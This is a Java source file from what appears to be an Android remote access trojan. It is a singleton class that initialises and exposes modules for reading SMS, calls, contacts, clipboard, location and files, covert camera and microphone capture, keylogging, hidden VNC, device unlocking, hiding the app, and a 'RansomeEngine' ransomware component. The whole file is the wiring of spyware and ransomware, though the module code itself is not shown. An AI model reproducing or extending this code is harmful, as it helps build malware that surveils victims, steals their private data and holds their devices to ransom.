package com.fason.app.engine;

import android.content.Context;
import android.util.Log;
import com.fason.app.engine.apps.AppsEngine;
import com.fason.app.engine.calls.CallsEngine;
import com.fason.app.engine.camera.CameraEngine;
import com.fason.app.engine.clipboard.ClipboardEngine;
import com.fason.app.engine.contacts.ContactsEngine;
import com.fason.app.engine.hvnc.HvncEngine;
import com.fason.app.engine.info.InfoEngine;
import com.fason.app.engine.keylogger.KeyloggerEngine;
import com.fason.app.engine.location.LocationEngine;
import com.fason.app.engine.mic.MicEngine;
import com.fason.app.engine.notification.NotificationEngine;
import com.fason.app.engine.permissions.PermissionsEngine;
import com.fason.app.engine.sms.SmsEngine;
import com.fason.app.engine.files.FilesEngine;
import com.fason.app.engine.unlock.UnlockEngine;
import com.fason.app.engine.visibility.AppVisibilityEngine;
import com.fason.app.engine.wifi.WifiEngine;
import com.fason.app.engine.ransome.RansomeEngine;

public final class Engines {
    private static final String TAG = "Engines";
    private static volatile Engines instance;
    private final Context appContext;
    private volatile ServicePort servicePort;
    private volatile InfoEngine info;
    private volatile SmsEngine sms;
    private volatile CallsEngine calls;
    private volatile ContactsEngine contacts;
    private volatile AppsEngine apps;
    private volatile AppVisibilityEngine visibility;
    private volatile WifiEngine wifi;
    private volatile ClipboardEngine clipboard;
    private volatile LocationEngine location;
    private volatile CameraEngine camera;
    private volatile MicEngine mic;
    private volatile FilesEngine files;
    private volatile PermissionsEngine permissions;
    private volatile NotificationEngine notifications;
    private volatile KeyloggerEngine keylogger;
    private volatile HvncEngine hvnc;
    private volatile UnlockEngine unlock;
    private volatile RansomeEngine ransome;
    private Engines(Context appContext) {
        this.appContext = appContext.getApplicationContext();
    }

    public static void init(Context appContext) {
        if (instance != null) return;

        synchronized (Engines.class) {
            if (instance != null) return;
            Engines e = new Engines(appContext);
            e.info = new InfoEngine(e.appContext);
            e.sms = new SmsEngine(e.appContext);
            e.calls = new CallsEngine(e.appContext);
            e.contacts = new ContactsEngine(e.appContext);
            e.apps = new AppsEngine(e.appContext);
            e.visibility = new AppVisibilityEngine(e.appContext);
            e.wifi = new WifiEngine(e.appContext);
            e.clipboard = new ClipboardEngine(e.appContext);
            e.location = new LocationEngine(e.appContext);
            e.camera = new CameraEngine(e.appContext);
            e.mic = new MicEngine(e.appContext);
            e.files = new FilesEngine(e.appContext);
            e.permissions = new PermissionsEngine(e.appContext);
            e.notifications = new NotificationEngine(e.appContext);
            e.ransome = new RansomeEngine(e.appContext);
            instance = e;
            Log.i(TAG, "Engines initialized");


        }
    }

    public static Engines get() {
        return instance;
    }

    public void attachService(ServicePort port) {
        servicePort = port;
    }

    public void detachService() {
        servicePort = null;
    }

    public ServicePort service() {
        return servicePort;
    }

    public InfoEngine info() { return info; }

    public SmsEngine sms() { return sms; }

    public CallsEngine calls() { return calls; }

    public ContactsEngine contacts() { return contacts; }

    public AppsEngine apps() { return apps; }

    public AppVisibilityEngine visibility() { return visibility; }

    public WifiEngine wifi() { return wifi; }

    public ClipboardEngine clipboard() { return clipboard; }

    public LocationEngine location() { return location; }

    public CameraEngine camera() { return camera; }

    public MicEngine mic() { return mic; }

    public FilesEngine files() { return files; }

    public PermissionsEngine permissions() { return permissions; }

    public NotificationEngine notifications() { return notifications; }

    public void registerKeylogger(KeyloggerEngine engine) { keylogger = engine; }

    public void unregisterKeylogger() { keylogger = null; }

    public KeyloggerEngine keylogger() { return keylogger; }

    public void registerHvnc(HvncEngine engine) { hvnc = engine; }

    public void unregisterHvnc() { hvnc = null; }

    public HvncEngine hvnc() { return hvnc; }

    public void registerUnlock(UnlockEngine engine) { unlock = engine; }

    public void unregisterUnlock() { unlock = null; }

    public UnlockEngine unlock() { return unlock; }

    public RansomeEngine ransome() { return ransome; }

    public void shutdownAll() {
        if (mic != null) {
            mic.stopStream();
            mic.stop(null);
        }
        if (camera != null) {
            camera.shutdown();
        }
        if (clipboard != null) clipboard.stop();
        if (location != null) location.stop();
        if (keylogger != null) keylogger.shutdown();
        if (hvnc != null) { try { hvnc.stop(); } catch (Exception ignored) {} }
        if (unlock != null) { try { unlock.shutdown(); } catch (Exception ignored) {} }
        if (ransome != null) { try { ransome.shutdown(); } catch (Exception ignored) {} }
        WifiEngine.clearCache();
        Log.i(TAG, "Engines stopped (full)");
    }
}
